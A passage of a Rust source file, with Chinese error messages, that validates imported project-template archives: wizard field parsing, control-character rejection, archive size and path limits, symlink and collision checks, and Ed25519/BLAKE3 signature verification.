        && min_v > max_v
    {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 约束无效: minimum ({min_v}) > maximum ({max_v})"
        ));
    }
    let visible_when = parse_visible_when(obj, &key)?;

    Ok(TemplateWizardField {
        key,
        title,
        field_type,
        default_value,
        options,
        required,
        pattern,
        min_length,
        max_length,
        minimum,
        maximum,
        visible_when,
    })
}

fn parse_wizard_field_array(arr: &[serde_json::Value]) -> Result<Vec<TemplateWizardField>, String> {
    let mut out = Vec::with_capacity(arr.len());
    for item in arr {
        let Some(fobj) = item.as_object() else {
            return Err("wizard.schema.json `fields` 数组元素必须为对象".to_string());
        };
        let key = fobj
            .get("key")
            .or_else(|| fobj.get("name"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| "wizard.schema.json 字段缺少 `key`".to_string())?
            .to_string();
        let title = fobj
            .get("title")
            .or_else(|| fobj.get("label"))
            .or_else(|| fobj.get("label_zh"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(&key)
            .to_string();
        let field_type = parse_wizard_field_type(fobj, &key, true)?;
        let default_value = parse_wizard_default_value(fobj, &key, true)?;
        let options = parse_wizard_options(fobj, &key, true)?;
        let required = fobj
            .get("required")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        out.push(build_and_validate_wizard_field(
            fobj,
            key,
            title,
            field_type,
            default_value,
            options,
            required,
        )?);
    }
    Ok(out)
}

fn parse_wizard_schema(bytes: &[u8]) -> Result<Vec<TemplateWizardField>, String> {
    let val: serde_json::Value =
        serde_json::from_slice(bytes).map_err(|e| format!("wizard.schema.json 解析失败: {e}"))?;
    let Some(obj) = val.as_object() else {
        return Err("wizard.schema.json 根节点必须为 JSON 对象".to_string());
    };

    // Format A: `{"fields": [...]}`
    if let Some(fields_val) = obj.get("fields") {
        let Some(arr) = fields_val.as_array() else {
            return Err("wizard.schema.json `fields` 必须为数组".to_string());
        };
        return parse_wizard_field_array(arr);
    }

    // Format C: `{"steps": [{"fields": [...]}]}`
    if let Some(steps_val) = obj.get("steps") {
        let Some(steps_arr) = steps_val.as_array() else {
            return Err("wizard.schema.json `steps` 必须为数组".to_string());
        };
        let mut out = Vec::new();
        for step in steps_arr {
            let Some(step_obj) = step.as_object() else {
                return Err("wizard.schema.json `steps` 元素必须为对象".to_string());
            };
            if let Some(fv) = step_obj.get("fields") {
                if fv.is_null() {
                    continue;
                }
                let Some(fields_arr) = fv.as_array() else {
                    return Err("wizard.schema.json `steps[].fields` 必须为数组".to_string());
                };
                out.extend(parse_wizard_field_array(fields_arr)?);
            }
        }
        return Ok(out);
    }

    // Format B: JSON Schema `properties` + `required`
    let required_set: BTreeSet<String> = obj
        .get("required")
        .and_then(|v| v.as_array())
        .map(|arr| {
            arr.iter()
                .filter_map(|v| v.as_str().map(ToString::to_string))
                .collect()
        })
        .unwrap_or_default();

    let mut out = Vec::new();
    if let Some(props_val) = obj.get("properties")
        && !props_val.is_null()
    {
        let Some(props) = props_val.as_object() else {
            return Err("wizard.schema.json `properties` 必须为对象".to_string());
        };
        let mut keys: Vec<&String> = props.keys().collect();
        keys.sort();
        for key in keys {
            let Some(pobj) = props.get(key).and_then(|v| v.as_object()) else {
                return Err(format!(
                    "wizard.schema.json `properties.{key}` 必须为字段定义对象"
                ));
            };
            let title = pobj
                .get("title")
                .or_else(|| pobj.get("label_zh"))
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or(key.as_str())
                .to_string();
            let field_type = parse_wizard_field_type(pobj, key, false)?;
            let default_value = parse_wizard_default_value(pobj, key, false)?;
            let options = parse_wizard_options(pobj, key, false)?;
            let required = required_set.contains(key);
            out.push(build_and_validate_wizard_field(
                pobj,
                key.clone(),
                title,
                field_type,
                default_value,
                options,
                required,
            )?);
        }
    }
    Ok(out)
}

fn effective_field_candidate(
    key: &str,
    fields_by_key: &BTreeMap<&str, &TemplateWizardField>,
    provided: &BTreeMap<String, String>,
    project_name: &str,
    project_slug: &str,
) -> Option<String> {
    provided
        .get(key)
        .cloned()
        .filter(|v| !v.is_empty())
        .or_else(|| match key {
            "project_name" => Some(project_name.to_string()),
            "project_slug" => Some(project_slug.to_string()),
            _ => fields_by_key
                .get(key)
                .and_then(|f| f.default_value.clone()),
        })
}

fn is_wizard_field_visible(
    key: &str,
    fields_by_key: &BTreeMap<&str, &TemplateWizardField>,
    provided: &BTreeMap<String, String>,
    project_name: &str,
    project_slug: &str,
    visiting: &mut BTreeSet<String>,
) -> bool {
    let Some(field) = fields_by_key.get(key) else {
        return true;
    };
    let Some(ref cond) = field.visible_when else {
        return true;
    };
    if !visiting.insert(key.to_string()) {
        return false;
    }
    let parent_visible = if fields_by_key.contains_key(cond.key.as_str()) {
        is_wizard_field_visible(
            &cond.key,
            fields_by_key,
            provided,
            project_name,
            project_slug,
            visiting,
        )
    } else {
        true
    };
    visiting.remove(key);
    if !parent_visible {
        return false;
    }
    effective_field_candidate(
        &cond.key,
        fields_by_key,
        provided,
        project_name,
        project_slug,
    )
    .is_some_and(|v| v == cond.equals)
}

/// IMP-11: reject newlines / ASCII control characters in project names and wizard answers
/// so placeholder expansion cannot inject multi-line YAML/shell payloads.
fn reject_answer_control_chars(label: &str, value: &str) -> Result<(), PmError> {
    if value.chars().any(|c| c == '\n' || c == '\r' || (c.is_control() && c != '\t')) {
        return Err(PmError::InvalidParam(format!(
            "模板向导参数 `{label}` 不能包含换行或控制字符"
        )));
    }
    Ok(())
}

fn resolve_and_validate_wizard_answers(
    wizard_fields: &[TemplateWizardField],
    provided: &BTreeMap<String, String>,
    project_name: &str,
    project_slug: &str,
) -> Result<BTreeMap<String, String>, PmError> {
    reject_answer_control_chars("project_name", project_name)?;
    reject_answer_control_chars("project_slug", project_slug)?;
    for (k, v) in provided {
        reject_answer_control_chars(k, v)?;
    }

    let mut resolved = provided.clone();
    resolved.insert("project_name".to_string(), project_name.to_string());
    resolved.insert("project_slug".to_string(), project_slug.to_string());

    let fields_by_key: BTreeMap<&str, &TemplateWizardField> =
        wizard_fields.iter().map(|f| (f.key.as_str(), f)).collect();

    for field in wizard_fields {
        let mut visiting = BTreeSet::new();
        if !is_wizard_field_visible(
            &field.key,
            &fields_by_key,
            provided,
            project_name,
            project_slug,
            &mut visiting,
        ) {
            // R-08: Ignore & strip answers for currently hidden conditional fields so stale/invalid
            // hidden values neither bypass validation nor pollute rendered files or `.template-lock.json`.
            if !matches!(field.key.as_str(), "project_name" | "project_slug") {
                resolved.remove(&field.key);
            }
            continue;
        }

        let candidate = effective_field_candidate(
            &field.key,
            &fields_by_key,
            provided,
            project_name,
            project_slug,
        );

        if field.required
            && candidate
                .as_deref()
                .map(str::trim)
                .is_none_or(str::is_empty)
        {
            return Err(PmError::InvalidParam(format!(
                "模板向导必填参数 `{}` ({}) 不能为空",
                field.title, field.key
            )));
        }

        let Some(val) = candidate else {
            if matches!(field.field_type.as_str(), "integer" | "number" | "boolean") {
                resolved.remove(&field.key);
            }
            continue;
        };

        reject_answer_control_chars(&field.key, &val)?; // Defaults are answers too.
        if !field.options.is_empty() && !field.options.iter().any(|opt| opt == &val) {
            return Err(PmError::InvalidParam(format!(
                "模板向导参数 `{}` ({}) 的值 `{val}` 不在允许选项中: {}",
                field.title,
                field.key,
                field.options.join(", ")
            )));
        }
        let char_len = val.chars().count();
        if let Some(min_l) = field.min_length
            && char_len < min_l as usize
        {
            return Err(PmError::InvalidParam(format!(
                "模板向导参数 `{}` ({}) 长度 {char_len} 小于最小长度 {min_l}",
                field.title, field.key
            )));
        }
        if let Some(max_l) = field.max_length
            && char_len > max_l as usize
        {
            return Err(PmError::InvalidParam(format!(
                "模板向导参数 `{}` ({}) 长度 {char_len} 超过最大长度 {max_l}",
                field.title, field.key
            )));
        }
        if let Some(ref pat) = field.pattern {
            let re = regex::Regex::new(pat).map_err(|e| {
                PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 正则 `{pat}` 无效: {e}",
                    field.title, field.key
                ))
            })?;
            if !re.is_match(&val) {
                return Err(PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 的值 `{val}` 不符合校验规则 `{pat}`",
                    field.title, field.key
                )));
            }
        }
        if field.field_type == "boolean" && !matches!(val.as_str(), "true" | "false") {
            return Err(PmError::InvalidParam(format!(
                "模板向导参数 `{}` ({}) 的值 `{val}` 不是有效布尔值（仅允许 true 或 false）",
                field.title, field.key
            )));
        }
        if field.minimum.is_some()
            || field.maximum.is_some()
            || matches!(field.field_type.as_str(), "integer" | "number")
        {
            let num = val.trim().parse::<f64>().map_err(|_| {
                PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 的值 `{val}` 不是有效数字",
                    field.title, field.key
                ))
            })?;
            if !num.is_finite() {
                return Err(PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 必须为有限数字",
                    field.title, field.key
                )));
            }
            if field.field_type == "integer" && val.trim().parse::<i64>().is_err() {
                return Err(PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 必须为整数",
                    field.title, field.key
                )));
            }
            if let Some(min_v) = field.minimum
                && num < min_v
            {
                return Err(PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 的值 {num} 小于最小值 {min_v}",
                    field.title, field.key
                )));
            }
            if let Some(max_v) = field.maximum
                && num > max_v
            {
                return Err(PmError::InvalidParam(format!(
                    "模板向导参数 `{}` ({}) 的值 {num} 超过最大值 {max_v}",
                    field.title, field.key
                )));
            }
        }
        resolved.insert(field.key.clone(), val);
    }

    Ok(resolved)
}

fn validate_template_recipes(
    scaffold_files: &[(String, Vec<u8>)],
    safety_warnings: &mut Vec<String>,
) -> bool {
    let mut valid = true;
    let mut parsed_workspace: Option<wpmmcc_env_providers::WorkspaceRecipe> = None;

    // 1. Validate `scaffold/wpmmcc.json` when present (allowing partial fixtures like IL-06)
    if let Some((_, bytes)) = scaffold_files.iter().find(|(p, _)| p == "wpmmcc.json") {
        match std::str::from_utf8(bytes)
            .ok()
            .and_then(|s| serde_json::from_str::<serde_json::Value>(s).ok())
        {
            Some(serde_json::Value::Object(map)) => {
                match map.get("schema_version").and_then(|v| v.as_str()) {
                    Some("1.0") => {}
                    Some(other) => {
                        valid = false;
                        safety_warnings.push(format!(
                            "模板内置 wpmmcc.json schema_version `{other}` 不受支持（仅支持 \"1.0\"）"
                        ));
                    }
                    None => {
                        valid = false;
                        safety_warnings.push(
                            "模板内置 wpmmcc.json 缺少有效的 schema_version: \"1.0\"".to_string(),
                        );
                    }
                }
                if let Some(prof_val) = map.get("profile")
                    && serde_json::from_value::<ProjectProfile>(prof_val.clone()).is_err()
                {
                    valid = false;
                    safety_warnings.push(format!(
                        "模板内置 wpmmcc.json profile 非法: {prof_val}"
                    ));
                }
                if let Some(mode_val) = map.get("mode")
                    && serde_json::from_value::<ProjectMode>(mode_val.clone()).is_err()
                {
                    valid = false;
                    safety_warnings.push(format!(
                        "模板内置 wpmmcc.json mode 非法: {mode_val}"
                    ));
                }
                if let Some(frozen_val) = map.get("spec_frozen")
                    && !frozen_val.is_boolean()
                {
                    valid = false;
                    safety_warnings.push(
                        "模板内置 wpmmcc.json spec_frozen 必须为布尔值".to_string(),
                    );
                }
            }
            _ => {
                valid = false;
                safety_warnings.push("模板内置 wpmmcc.json 不是合法的 JSON 对象".to_string());
            }
        }
    }

    // 2. Validate `scaffold/workspace.toml` when present
    if let Some((_, bytes)) = scaffold_files.iter().find(|(p, _)| p == "workspace.toml") {
        match std::str::from_utf8(bytes) {
            Ok(text) => match wpmmcc_env_providers::parse_and_validate_workspace_recipe(text) {
                Ok(recipe) => parsed_workspace = Some(recipe),
                Err(err) => {
                    valid = false;
                    safety_warnings.push(format!("模板内置 workspace.toml 校验失败: {err}"));
                }
            },
            Err(_) => {
                valid = false;
                safety_warnings.push("模板内置 workspace.toml 不是合法 UTF-8 文本".to_string());
            }
        }
    }

    // 2b. Floating image tags (C-07 / S1-12): always warn in L-A.
    for (path, image_ref) in collect_floating_image_refs(scaffold_files) {
        safety_warnings.push(format!(
            "浮动镜像标签 `{image_ref}`（于 `{path}`）：付费/官方发布禁止 latest 类浮动 tag，请钉死版本或 digest"
        ));
    }

    // 3. Validate `scaffold/run.json` when present via single canonical protocol parser (M-08)
    if let Some((_, bytes)) = scaffold_files.iter().find(|(p, _)| p == "run.json") {
        match std::str::from_utf8(bytes) {
            Ok(text) => match parse_and_validate_run_manifest(text) {
                Ok(targets) => {
                    for target in targets {
                        if let Some(svc_id) = target
                            .service_id
                            .as_deref()
                            .map(str::trim)
                            .filter(|s| !s.is_empty())
                            && let Some(ref recipe) = parsed_workspace
                            && !recipe.services.iter().any(|s| s.id == svc_id)
                        {
                            valid = false;
                            safety_warnings.push(format!(
                                "模板内置 run.json 目标 `{}` 引用的 service_id `{svc_id}` 未在 workspace.toml 中声明",
                                target.id
                            ));
                        }
                    }
                }
                Err(err) => {
                    valid = false;
                    safety_warnings.push(format!("模板内置 run.json 校验失败: {err}"));
                }
            },
            Err(_) => {
                valid = false;
                safety_warnings.push("模板内置 run.json 不是合法 UTF-8 文本".to_string());
            }
        }
    }

    valid
}

fn build_concise_unified_diff(rel_posix: &str, local_bytes: &[u8], new_bytes: &[u8]) -> String {
    let (Ok(old_str), Ok(new_str)) = (
        std::str::from_utf8(local_bytes),
        std::str::from_utf8(new_bytes),
    ) else {
        return format!(
            "--- local/{rel_posix}\n+++ template/{rel_posix}\n@@ binary files differ ({} bytes vs {} bytes) @@\n",
            local_bytes.len(),
            new_bytes.len()
        );
    };
    let old_lines: Vec<&str> = old_str.lines().collect();
    let new_lines: Vec<&str> = new_str.lines().collect();
    let mut out = format!("--- local/{rel_posix}\n+++ template/{rel_posix}\n");
    let mut emitted = 0usize;
    const MAX_DIFF_LINES: usize = 60;
    let max_len = old_lines.len().max(new_lines.len());
    for idx in 0..max_len {
        let a = old_lines.get(idx).copied();
        let b = new_lines.get(idx).copied();
        if a == b {
            continue;
        }
        if emitted >= MAX_DIFF_LINES {
            out.push_str("... [diff preview truncated]\n");
            break;
        }
        out.push_str(&format!("@@ line {} @@\n", idx + 1));
        if let Some(la) = a {
            out.push_str(&format!("-{la}\n"));
            emitted += 1;
        }
        if let Some(lb) = b {
            out.push_str(&format!("+{lb}\n"));
            emitted += 1;
        }
    }
    out
}

struct ParsedTemplateArchive {
    report: TemplatePreviewReport,
    scaffold_files: Vec<(String, Vec<u8>)>,
    /// COMP-02: sanitized POSIX modes (only 0o644 or 0o755) keyed by scaffold rel path.
    scaffold_modes: BTreeMap<String, u32>,
}

/// COMP-02: collapse archive/source modes to 0644 or 0755; clear setuid/setgid/sticky.
fn sanitize_tplpkg_mode(raw_mode: u32) -> u32 {
    let bits = raw_mode & 0o777;
    if bits & 0o111 != 0 {
        0o755
    } else {
        0o644
    }
}

fn inspect_archive_file(tplpkg_path: &Path) -> Result<ParsedTemplateArchive, PmError> {
    inspect_archive_file_with_bounds(tplpkg_path, TemplateArchiveBounds::default())
}

fn inspect_archive_file_with_bounds(
    tplpkg_path: &Path,
    bounds: TemplateArchiveBounds,
) -> Result<ParsedTemplateArchive, PmError> {
    let meta = fs::metadata(tplpkg_path)?;
    if meta.len() > bounds.max_archive_bytes {
        return Err(PmError::ArchiveError(format!(
            "TEMPLATE_ARCHIVE_TOO_LARGE: 模板包压缩体积 {} bytes 超出上限 {} bytes",
            meta.len(),
            bounds.max_archive_bytes
        )));
    }
    let file = File::open(tplpkg_path)?;
    let bounded = BoundedRead {
        inner: BufReader::new(file),
        read: 0,
        limit: bounds.max_archive_bytes,
        err_msg: format!(
            "TEMPLATE_ARCHIVE_TOO_LARGE: 模板包压缩体积超出上限 {} bytes",
            bounds.max_archive_bytes
        ),
    };
    inspect_archive_reader_with_bounds(bounded, bounds)
}

#[cfg(test)]
fn inspect_archive_bytes_with_bounds(
    bytes: &[u8],
    bounds: TemplateArchiveBounds,
) -> Result<ParsedTemplateArchive, PmError> {
    if (bytes.len() as u64) > bounds.max_archive_bytes {
        return Err(PmError::ArchiveError(format!(
            "TEMPLATE_ARCHIVE_TOO_LARGE: 模板包压缩体积 {} bytes 超出上限 {} bytes",
            bytes.len(),
            bounds.max_archive_bytes
        )));
    }
    inspect_archive_reader_with_bounds(bytes, bounds)
}

fn inspect_archive_reader_with_bounds<R: Read>(
    reader: R,
    bounds: TemplateArchiveBounds,
) -> Result<ParsedTemplateArchive, PmError> {
    let decoder = zstd::stream::Decoder::new(reader)
        .map_err(|e| PmError::ArchiveError(format!("解压模板 .tplpkg 失败: {e}")))?;
    let max_tar_stream_bytes = bounds
        .max_total_uncompressed_bytes
        .saturating_add((bounds.max_entries as u64).saturating_mul(2048))
        .saturating_add(1024 * 1024);
    let bounded_decoder = BoundedRead {
        inner: decoder,
        read: 0,
        limit: max_tar_stream_bytes,
        err_msg: format!(
            "TEMPLATE_UNCOMPRESSED_TOO_LARGE: 模板解压流总体积超出安全上限 {} bytes",
            bounds.max_total_uncompressed_bytes
        ),
    };
    let mut archive = tar::Archive::new(bounded_decoder);

    let mut manifest_opt: Option<TemplateManifest> = None;
    let mut wizard_schema_bytes: Option<Vec<u8>> = None;
    let mut scaffold_files: Vec<(String, Vec<u8>)> = Vec::new();
    let mut scaffold_modes: BTreeMap<String, u32> = BTreeMap::new();
    let mut safety_warnings: Vec<String> = Vec::new();
    let mut security_fatal = false;
    let mut entry_count = 0usize;
    let mut total_uncompressed_bytes = 0u64;
    let mut seen_collision_keys: BTreeSet<String> = BTreeSet::new();

    for entry_res in archive
        .entries()
        .map_err(|e| PmError::ArchiveError(format!("读取模板归档失败: {e}")))?
    {
        let mut entry =
            entry_res.map_err(|e| PmError::ArchiveError(format!("读取模板成员失败: {e}")))?;
        entry_count = entry_count.saturating_add(1);
        if entry_count > bounds.max_entries {
            return Err(PmError::ArchiveError(format!(
                "TEMPLATE_ARCHIVE_TOO_MANY_ENTRIES: 模板归档成员数超出上限 ({})",
                bounds.max_entries
            )));
        }
        let kind = entry.header().entry_type();
        if kind.is_symlink() || kind.is_hard_link() || (!kind.is_file() && !kind.is_dir()) {
            security_fatal = true;
            safety_warnings.push("包含禁止的符号链接/硬链接条目".to_string());
            continue;
        }
        // Prefer raw archive path bytes (not host Path) so literal `\` is rejected like cloud scan.
        let raw_path = String::from_utf8_lossy(&entry.path_bytes()).into_owned();
        let norm = match wpmmcc_protocol::archive_path::normalize(&raw_path) {
            Ok(n) => n.posix,
            Err(err) => {
                security_fatal = true;
                safety_warnings.push(format!("{err}: {raw_path}"));
                continue;
            }
        };
        // H04: collision_key duplicates are security_fatal (scan must equal install),
        // including directory entries (file↔dir / dir↔dir collisions).
        let ckey = wpmmcc_protocol::archive_path::collision_key(
            &wpmmcc_protocol::archive_path::NormPath {
                posix: norm.clone(),
            },
        );
        if !seen_collision_keys.insert(ckey) {
            security_fatal = true;
            safety_warnings.push(format!("模板包不允许重复归档路径（碰撞）: {norm}"));
            continue;
        }
        // H04: excluded names (incl. case variants like `.GIT` / `scaffold/.mcp.json`) reject the whole package.
        if crate::is_workspace_excluded(&norm) {
            security_fatal = true;
            safety_warnings.push(format!("模板包包含禁止路径: {norm}"));
            continue;
        }
        if kind.is_dir() {
            continue;
        }

        let declared_mode = sanitize_tplpkg_mode(entry.header().mode().unwrap_or(0o644));
        let declared_size = entry.header().size().unwrap_or(0);
        if declared_size > bounds.max_entry_bytes {
            return Err(PmError::ArchiveError(format!(
                "TEMPLATE_ENTRY_TOO_LARGE: 模板成员 `{norm}` 解压体积 {declared_size} bytes 超出单文件上限 {} bytes",
                bounds.max_entry_bytes
            )));
        }
        if total_uncompressed_bytes.saturating_add(declared_size)
            > bounds.max_total_uncompressed_bytes
        {
            return Err(PmError::ArchiveError(format!(
                "TEMPLATE_UNCOMPRESSED_TOO_LARGE: 模板解压总体积超出上限 {} bytes（触发成员 `{norm}`）",
                bounds.max_total_uncompressed_bytes
            )));
        }

        let remaining_total = bounds
            .max_total_uncompressed_bytes
            .saturating_sub(total_uncompressed_bytes);
        let read_cap = bounds.max_entry_bytes.min(remaining_total);
        let mut buf = Vec::with_capacity(declared_size.min(64 * 1024) as usize);
        (&mut entry)
            .take(read_cap.saturating_add(1))
            .read_to_end(&mut buf)
            .map_err(|e| PmError::ArchiveError(format!("读取模板成员 `{norm}` 失败: {e}")))?;

        if (buf.len() as u64) > bounds.max_entry_bytes {
            return Err(PmError::ArchiveError(format!(
                "TEMPLATE_ENTRY_TOO_LARGE: 模板成员 `{norm}` 解压体积超出单文件上限 {} bytes",
                bounds.max_entry_bytes
            )));
        }
        total_uncompressed_bytes = total_uncompressed_bytes.saturating_add(buf.len() as u64);
        if total_uncompressed_bytes > bounds.max_total_uncompressed_bytes {
            return Err(PmError::ArchiveError(format!(
                "TEMPLATE_UNCOMPRESSED_TOO_LARGE: 模板解压总体积超出上限 {} bytes（触发成员 `{norm}`）",
                bounds.max_total_uncompressed_bytes
            )));
        }

        if norm == "template.json" {
            manifest_opt = Some(serde_json::from_slice(&buf)?);
        } else if norm == "wizard.schema.json" {
            wizard_schema_bytes = Some(buf);
        } else if let Some(rel) = norm.strip_prefix("scaffold/") {
            let lower = rel.to_ascii_lowercase();
            if lower.ends_with(".sh")
                || lower.ends_with(".ps1")
                || lower.ends_with(".bat")
                || lower.ends_with(".exe")
                || lower.contains("postinstall")
            {
                safety_warnings.push(format!(
                    "包含脚本或可执行文件 `{rel}`（wpmmcc-dev 导入时绝不自动执行）"
                ));
            }
            scaffold_modes.insert(rel.to_string(), declared_mode);
            scaffold_files.push((rel.to_string(), buf));
        }
    }

    let manifest = manifest_opt
        .ok_or_else(|| PmError::ArchiveError("模板包缺少必需的 template.json 元数据".to_string()))?;
    ensure_template_schema_version_1x(&manifest.schema_version, "template.json")?;

    let has_sig_metadata = manifest.content_blake3.is_some()
        || manifest.signature_b64.is_some()
        || manifest.signer_public_key_b64.is_some();

    let mut signature_verified = false;
    let mut signer_public_key_b64: Option<String> = None;

    if has_sig_metadata {
        let verified = match (
            manifest.content_blake3.as_deref(),
            manifest.signer_public_key_b64.as_deref(),
            manifest.signature_b64.as_deref(),
        ) {
            (Some(expected_b3), Some(pub_b64), Some(sig_b64)) => {
                match template_content_blake3_matches(
                    expected_b3,
                    &manifest,
                    wizard_schema_bytes.as_deref(),
                    &scaffold_files,
                ) {
                    Some(matched_b3) => {
                        let msg = canonical_tplpkg_signing_message(
                            &manifest.template_id,
                            &manifest.version,
                            &matched_b3,
                        );
                        verify_ed25519_b64(pub_b64, msg.as_bytes(), sig_b64)
                    }
                    None => false,
                }
            }
            _ => false,
        };

        if verified {
            signature_verified = true;
            signer_public_key_b64 = manifest.signer_public_key_b64.clone();
        } else {
            security_fatal = true;
            signature_verified = false;
            safety_warnings.push(TPLPKG_SIG_VERIFY_FAILED_WARNING.to_string());
        }
    }

    // TL-06: Parse wizard.schema.json into strongly-typed `TemplateWizardField` list.
    let mut recipe_valid = true;
    let wizard_fields = if let Some(ref wb) = wizard_schema_bytes {
        match parse_wizard_schema(wb) {
            Ok(fields) => fields,
            Err(err) => {
                recipe_valid = false;
                security_fatal = true;
                safety_warnings.push(err);
                Vec::new()
            }
        }
    } else {
        Vec::new()
    };

    // TL-04: Strictly validate bundled wpmmcc.json, workspace.toml, and run.json BEFORE import/upgrade.
    if !validate_template_recipes(&scaffold_files, &mut safety_warnings) {
        recipe_valid = false;
        security_fatal = true;
    }

    // Validate optional migrations.renames[] rules in manifest.
    if let Some(ref mig) = manifest.migrations {
        for r in &mig.renames {
            let valid_from = normalize_safe_rel_path(Path::new(r.from.trim()))
                .ok()
                .filter(|p| is_safe_template_manageable_path(p));
            let valid_to = normalize_safe_rel_path(Path::new(r.to.trim()))
                .ok()
                .filter(|p| is_safe_template_manageable_path(p));
            match (valid_from, valid_to) {
                (Some(f), Some(t)) if f != t => {}
                _ => {
                    security_fatal = true;
                    safety_warnings.push(format!(
                        "模板声明了非法或越权的 migrations.renames 规则: `{}` -> `{}`",
                        r.from, r.to
                    ));
                }
            }
        }
    }

    // IMP-05: warn (non-fatal) when managed_paths overreach into business code.
    let safe_managed_paths: Vec<String> = manifest
        .managed_paths
        .iter()
        .filter(|p| is_safe_template_manageable_path(p))
        .cloned()
        .collect();
    for raw in &manifest.managed_paths {
        if !is_safe_template_manageable_path(raw) {
            safety_warnings.push(format!(
                "模板 managed_paths 声明了非托管白名单路径 `{raw}`：预览/导入将忽略托管，文件仍可安装但不进入升级覆盖集"
            ));
        }
    }

    let official_pub = std::env::var("WPMMCC_TEMPLATE_REGISTRY_PUBKEY").ok();
    let signature_trust_level = classify_signature_trust_level(
        has_sig_metadata,
        signature_verified,
        signer_public_key_b64.as_deref(),
        official_pub.as_deref(),
    );

    let files: Vec<String> = scaffold_files.iter().map(|(p, _)| p.clone()).collect();
    let file_count = files.len().min(u32::MAX as usize) as u32;

    // IMP-06-NARROW: preview group for Agent/IDE behavior files (full text) + instruction warnings.
    let agent_ide_behavior_files =
        crate::agent_ide_behavior::collect_agent_ide_behavior_files(&scaffold_files);
    crate::agent_ide_behavior::push_instruction_file_warnings(
        &scaffold_files,
        &mut safety_warnings,
    );
    for f in &agent_ide_behavior_files {
        if f.will_quarantine {
            safety_warnings.push(format!(
                "自动运行/钩子文件 `{}` 在未受信导入时将写入 `.wpmmcc-dev/quarantine/`，受信后可由人类放行",
                f.path
            ));
        }
    }

    let report = TemplatePreviewReport {
        managed_paths: safe_managed_paths,
        manifest,
        file_count,
        files,
        safety_warnings,
        safe_to_import: !security_fatal && recipe_valid,
        signature_verified,
        signer_public_key_b64,
        signature_trust_level,
        wizard_fields,
        recipe_valid,
        agent_ide_behavior_files,
    };

    Ok(ParsedTemplateArchive {
        report,
        scaffold_files,
        scaffold_modes,
    })
}

fn classify_signature_trust_level(
    has_sig_metadata: bool,
    signature_verified: bool,
    signer_public_key_b64: Option<&str>,
    official_pubkey_env: Option<&str>,
) -> String {
    if !has_sig_metadata {
        return "unsigned".to_string();
    }
    if !signature_verified {
        return "tampered".to_string();
    }
    let official_pub = official_pubkey_env
        .map(str::trim)
        .filter(|s| !s.is_empty());
    if let (Some(official), Some(actual)) = (official_pub, signer_public_key_b64)
        && official == actual.trim()
    {
        "official_verified".to_string()
    } else {
        "third_party_signed".to_string()
    }
}

fn hash_len_prefixed(hasher: &mut blake3::Hasher, data: &[u8]) {
    hasher.update(&(data.len() as u64).to_le_bytes());
    hasher.update(data);
}

fn hash_optional_str(hasher: &mut blake3::Hasher, value: Option<&str>) {
    match value {
        Some(s) => {
            hasher.update(&[1u8]);
            hash_len_prefixed(hasher, s.as_bytes());
        }
        None => {
            hasher.update(&[0u8]);
        }
    }
}

/// Content-hash fields covered by `wpmmcc-tplpkg-content-v2`:
/// `schema_version`, `template_id`, `name`, `version`, `profile`, `description`, `author`,
/// `primary_category`, `category`, `created_at`, `managed_paths`, wizard schema bytes,
/// scaffold file paths/bytes, and `migrations.renames` (when present).
/// Signature metadata (`content_blake3` / `signer_*` / `signature_*`) is intentionally excluded.
fn compute_template_content_blake3(
    manifest: &TemplateManifest,
    wizard_schema_bytes: Option<&[u8]>,
    scaffold_files: &[(String, Vec<u8>)],
) -> String {
    let mut hasher = blake3::Hasher::new();
    hasher.update(b"wpmmcc-tplpkg-content-v2\n");
    hash_len_prefixed(&mut hasher, manifest.schema_version.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.template_id.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.name.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.version.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.profile.as_str().as_bytes());
    hash_len_prefixed(&mut hasher, manifest.description.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.author.as_bytes());
    hash_optional_str(&mut hasher, manifest.primary_category.as_deref());
    hash_optional_str(&mut hasher, manifest.category.as_deref());
    hash_len_prefixed(&mut hasher, manifest.created_at.as_bytes());
    hasher.update(&(manifest.managed_paths.len() as u64).to_le_bytes());
    for mp in &manifest.managed_paths {
        hash_len_prefixed(&mut hasher, mp.as_bytes());
    }
    match wizard_schema_bytes {
        Some(wb) => {
            hasher.update(&[1u8]);
            hash_len_prefixed(&mut hasher, wb);
        }
        None => {
            hasher.update(&[0u8]);
        }
    }
    let mut sorted: Vec<(&str, &[u8])> = scaffold_files
        .iter()
        .map(|(p, b)| (p.as_str(), b.as_slice()))
        .collect();
    sorted.sort_by(|a, b| a.0.cmp(b.0));
    hasher.update(&(sorted.len() as u64).to_le_bytes());
    for (rel_posix, bytes) in sorted {
        hash_len_prefixed(&mut hasher, rel_posix.as_bytes());
        hash_len_prefixed(&mut hasher, bytes);
    }
    if let Some(ref mig) = manifest.migrations
        && !mig.renames.is_empty()
    {
        hasher.update(b"migrations-renames-v1\n");
        hasher.update(&(mig.renames.len() as u64).to_le_bytes());
        for r in &mig.renames {
            hash_len_prefixed(&mut hasher, r.from.as_bytes());
            hash_len_prefixed(&mut hasher, r.to.as_bytes());
        }
    }
    hasher.finalize().to_hex().to_string()
}

// compat: since 2026-05, remove once market packs are re-signed under content-v2
fn compute_template_content_blake3_v1_compat(
    manifest: &TemplateManifest,
    wizard_schema_bytes: Option<&[u8]>,
    scaffold_files: &[(String, Vec<u8>)],
) -> String {
    let mut hasher = blake3::Hasher::new();
    hasher.update(b"wpmmcc-tplpkg-content-v1\n");
    hash_len_prefixed(&mut hasher, manifest.template_id.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.name.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.version.as_bytes());
    hash_len_prefixed(&mut hasher, manifest.profile.as_str().as_bytes());
